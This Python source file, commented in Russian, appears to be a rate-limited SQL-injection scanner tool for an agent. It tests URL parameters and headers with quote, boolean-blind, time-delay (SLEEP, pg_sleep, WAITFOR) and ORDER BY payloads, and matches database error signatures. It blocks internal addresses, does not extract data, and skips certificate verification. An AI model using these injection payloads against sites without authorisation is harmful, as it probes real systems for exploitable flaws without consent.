"""Неразрушающая проверка веб-приложения на признаки SQL-инъекций.

Агент уже ограничил цель областью пользователя. Здесь дополнительно: резолвим хост в
ПУБЛИЧНЫЙ IPv4 через dns.google и ходим по закреплённому IP с правильными Host/SNI — чтобы
локальная (split-horizon) DNS-запись не увела проверку во внутреннюю сеть. Данные из БД не
выгружаем: только признаки инъекций. Лимиты запросов зашиты и не настраиваются.
"""
import http.client
import ipaddress
import re
import socket
import ssl
import sys
import time
import urllib.parse
from concurrent.futures import ThreadPoolExecutor

from common import client as c

THREADS = 3
REQ_TIMEOUT = 15
MAX_PARAMS = 8          # не больше стольких параметров проверяем
MAX_REQUESTS = 150      # жёсткий потолок на весь запуск
SLEEP = 3               # секунд для time-based (одна короткая задержка)
BODY_LIMIT = 200_000    # байт ответа читаем максимум
COMPARE = 20_000        # символов сравниваем для boolean-blind

# сигнатуры ошибок СУБД в теле ответа
ERRORS = {
    "MySQL": r"SQL syntax.*MySQL|valid MySQL result|mysqli?_|MySqlException|check the manual that corresponds to your (?:MySQL|MariaDB)|You have an error in your SQL syntax",
    "PostgreSQL": r"PostgreSQL.*ERROR|pg_query\(|PSQLException|unterminated quoted string|syntax error at or near",
    "MSSQL": r"Microsoft SQL (?:Server|Native)|ODBC SQL Server Driver|Unclosed quotation mark|System\.Data\.SqlClient|OLE DB.*SQL Server|Incorrect syntax near",
    "Oracle": r"ORA-\d{5}|Oracle error|Oracle.*Driver|quoted string not properly terminated",
    "SQLite": r"SQLite/JDBCDriver|SQLite\.Exception|System\.Data\.SQLite|sqlite3?\.OperationalError|unrecognized token",
    "Generic": r"JDBCException|odbc_exec\(|database error|SQL command not properly ended",
}
ERROR_RE = {k: re.compile(v, re.I) for k, v in ERRORS.items()}

# неразрушающие пейлоады (только чтение/синтаксис, без изменения данных)
QUOTES = ["'", '"', "')", "';", "`", "\\"]
TRUE_FALSE = [("'||'1'='1", "'||'1'='2"), ("' AND '1'='1", "' AND '1'='2"), (" AND 1=1", " AND 1=2")]
TIME_PAYLOADS = [
    "' AND SLEEP({})-- -", "' OR SLEEP({})-- -", "\" AND SLEEP({})-- -",
    " AND SLEEP({})", "';SELECT pg_sleep({})-- -", "';WAITFOR DELAY '0:0:{}'-- -",
]

_count = 0


def budget():
    global _count
    if _count >= MAX_REQUESTS:
        raise RuntimeError("достигнут лимит запросов")
    _count += 1


def resolve(host):
    """Хост → публичный IPv4 через dns.google. Внутренние и зарезервированные адреса отклоняем."""
    try:
        if not ipaddress.ip_address(host).is_global:
            sys.exit(f"{host} — внутренний или зарезервированный адрес, проверка отклонена")
        return host
    except ValueError:
        pass
    answer = c.get(c.url("https://dns.google/resolve", name=host, type="A"), timeout=15).get("Answer") or []
    for a in answer:
        if a.get("type") == 1:
            try:
                if ipaddress.ip_address(a["data"]).is_global:
                    return a["data"]
            except ValueError:
                pass
    sys.exit(f"{host}: публичный IPv4 не найден (возможно внутренняя DNS-запись). Проверка отклонена")


def fetch(ip, tls, host, path, port=None, method="GET", headers=None, body=None, timeout=REQ_TIMEOUT):
    """Запрос по закреплённому IP с Host и SNI = исходный хост. Сертификат не проверяем
    (ходим по IP на своём же хосте), но содержимое БД не трогаем."""
    budget()
    default = 443 if tls else 80
    port = port or default
    raw = socket.create_connection((ip, port), timeout=timeout)
    try:
        if tls:
            ctx = ssl._create_unverified_context()
            ctx.set_alpn_protocols(["http/1.1"])
            sock = ctx.wrap_socket(raw, server_hostname=host)
        else:
            sock = raw
        conn = http.client.HTTPConnection(ip, port, timeout=timeout)
        conn.sock = sock
        host_header = host if port == default else f"{host}:{port}"
        h = {"Host": host_header, "User-Agent": "osint-toolkit/0.1", "Accept": "*/*",
             "Accept-Language": "en", "Connection": "close"}
        if headers:
            h.update(headers)
        start = time.monotonic()
        conn.request(method, path or "/", body=body, headers=h)
        resp = conn.getresponse()
        data = resp.read(BODY_LIMIT)
        elapsed = time.monotonic() - start
        text = data.decode("utf-8", "replace")
        status = resp.status
        server = resp.getheader("Server", "")
        conn.close()
        return {"status": status, "len": len(text), "text": text, "elapsed": elapsed, "server": server}
    finally:
        try:
            raw.close()
        except OSError:
            pass


def db_error(text, baseline_text):
    """Возвращает (СУБД, фрагмент), если в ответе появилась ошибка СУБД, которой не было в базовом ответе."""
    for name, rx in ERROR_RE.items():
        m = rx.search(text)
        if m and not rx.search(baseline_text):
            return name, m.group(0)[:200]
    return None, None


def similarity(a, b):
    import difflib
    return difflib.SequenceMatcher(None, a[:COMPARE], b[:COMPARE]).ratio()


def rebuild(parts, params):
    return urllib.parse.urlunsplit((parts.scheme, parts.netloc, parts.path,
                                    urllib.parse.urlencode(params), parts.fragment))


def inject(params, i, payload):
    out = list(params)
    k, v = out[i]
    out[i] = (k, v + payload)
    return out


def test_error(req, parts, params, i, base):
    for payload in QUOTES:
        qs = rebuild(parts, inject(params, i, payload))
        r = req(qs)
        if not r:
            continue
        dbms, frag = db_error(r["text"], base["text"])
        if dbms:
            return {"param": params[i][0], "test": "error_based", "dbms": dbms,
                    "payload": payload, "confidence": "высокая", "evidence": frag}
    return None


def test_boolean(req, parts, params, i, base):
    for true_p, false_p in TRUE_FALSE:
        rt = req(rebuild(parts, inject(params, i, true_p)))
        rf = req(rebuild(parts, inject(params, i, false_p)))
        if not rt or not rf:
            continue
        sim_true = similarity(base["text"], rt["text"])
        sim_false = similarity(base["text"], rf["text"])
        # true-условие возвращает почти базовую страницу, false — заметно отличается
        if sim_true >= 0.95 and sim_true - sim_false >= 0.1 and rt["status"] == base["status"]:
            return {"param": params[i][0], "test": "boolean_blind", "payload": true_p,
                    "confidence": "средняя",
                    "evidence": f"sim(true)={sim_true:.2f}, sim(false)={sim_false:.2f}"}
    return None


def test_time(req, parts, params, i, baseline_rtt):
    for tmpl in TIME_PAYLOADS:
        payload = tmpl.format(SLEEP)
        r = req(rebuild(parts, inject(params, i, payload)))
        if r and r["elapsed"] >= baseline_rtt + SLEEP * 0.8:
            # подтверждаем повтором, чтобы отсеять случайную задержку сети
            r2 = req(rebuild(parts, inject(params, i, payload)))
            if r2 and r2["elapsed"] >= baseline_rtt + SLEEP * 0.8:
                return {"param": params[i][0], "test": "time_blind", "payload": payload,
                        "confidence": "высокая",
                        "evidence": f"задержка {r['elapsed']:.1f}s при базовом RTT {baseline_rtt:.2f}s"}
    return None


def test_union(req, parts, params, i, base):
    last_ok = 0
    for n in range(1, 13):
        r = req(rebuild(parts, inject(params, i, f"' ORDER BY {n}-- -")))
        if not r:
            break
        dbms, _ = db_error(r["text"], base["text"])
        changed = r["status"] >= 500 or dbms
        if changed:
            break
        last_ok = n
    if 0 < last_ok < 12:
        return {"param": params[i][0], "test": "union_probe", "confidence": "средняя",
                "evidence": f"ORDER BY проходит до {last_ok} — вероятно столько колонок"}
    return None


def test_headers(req_headers, base):
    findings = []
    probes = {"User-Agent": "osint-toolkit/0.1'", "Referer": "https://example.com/'",
              "X-Forwarded-For": "127.0.0.1'", "X-Forwarded-Host": "example.com'",
              "Cookie": "probe=1'"}
    for header, value in probes.items():
        r = req_headers({header: value})
        if not r:
            continue
        dbms, frag = db_error(r["text"], base["text"])
        if dbms:
            findings.append({"param": f"header:{header}", "test": "header_injection", "dbms": dbms,
                             "confidence": "высокая", "evidence": frag})
    return findings


def audit(mode, url):
    parts = urllib.parse.urlsplit(url)
    host = parts.hostname
    tls = parts.scheme == "https"
    port = parts.port
    ip = resolve(host)
    path = parts.path or "/"
    params = urllib.parse.parse_qsl(parts.query, keep_blank_values=True)[:MAX_PARAMS]

    def req(full_url):
        p = urllib.parse.urlsplit(full_url)
        target = p.path + ("?" + p.query if p.query else "")
        try:
            return fetch(ip, tls, host, target or "/", port=port)
        except (OSError, ssl.SSLError, http.client.HTTPException, RuntimeError):
            return None

    def req_headers(extra):
        try:
            return fetch(ip, tls, host, path + ("?" + parts.query if parts.query else ""), port=port, headers=extra)
        except (OSError, ssl.SSLError, http.client.HTTPException, RuntimeError):
            return None

    base = req(url)
    if not base:
        sys.exit(f"{host}: цель не ответила по {parts.scheme} на публичном IP {ip}")

    findings = []
    notes = []

    if mode == "sqli_headers_check":
        findings += test_headers(req_headers, base)
    elif not params:
        notes.append("в URL нет параметров запроса — для этого режима укажите ссылку с параметрами, например ?id=1")
    else:
        # базовый RTT для time-based: медиана нескольких обычных запросов
        rtts = []
        for _ in range(3):
            r = req(url)
            if r:
                rtts.append(r["elapsed"])
        baseline_rtt = sorted(rtts)[len(rtts) // 2] if rtts else base["elapsed"]

        for i in range(len(params)):
            try:
                if mode in ("sqli_scan", "sqli_error_based"):
                    f = test_error(req, parts, params, i, base)
                    if f:
                        findings.append(f)
                if mode in ("sqli_scan", "sqli_boolean_blind"):
                    f = test_boolean(req, parts, params, i, base)
                    if f:
                        findings.append(f)
                if mode in ("sqli_scan", "sqli_time_blind"):
                    f = test_time(req, parts, params, i, baseline_rtt)
                    if f:
                        findings.append(f)
                if mode == "sqli_union_probe":
                    f = test_union(req, parts, params, i, base)
                    if f:
                        findings.append(f)
                if mode == "sqli_order_by":
                    f = test_error(req, parts, params, i, base)  # ошибка при порче сортировки
                    if f:
                        f["test"] = "order_by"
                        findings.append(f)
            except RuntimeError:
                notes.append("достигнут лимит запросов, проверка остановлена")
                break

    high = any(f["confidence"] == "высокая" for f in findings)
    verdict = ("вероятна SQL-инъекция" if high else
               "возможны признаки SQL-инъекции" if findings else
               "признаков SQL-инъекции не найдено")

    return {
        "target": url, "resolved_ip": ip, "scheme": parts.scheme, "mode": mode,
        "params_tested": [k for k, _ in params],
        "findings": findings,
        "requests_sent": _count,
        "verdict": verdict,
        "notes": notes,
        "note": "Проверка неразрушающая, данные из БД не выгружаются. Тестируйте только свои системы или с письменного разрешения.",
    }


def main(mode, url):
    c.out(audit(mode, c.link(url)))


if __name__ == "__main__":
    if len(sys.argv) != 3:
        sys.exit("Использование: python tool.py <mode> <url>")
    main(sys.argv[1], sys.argv[2])
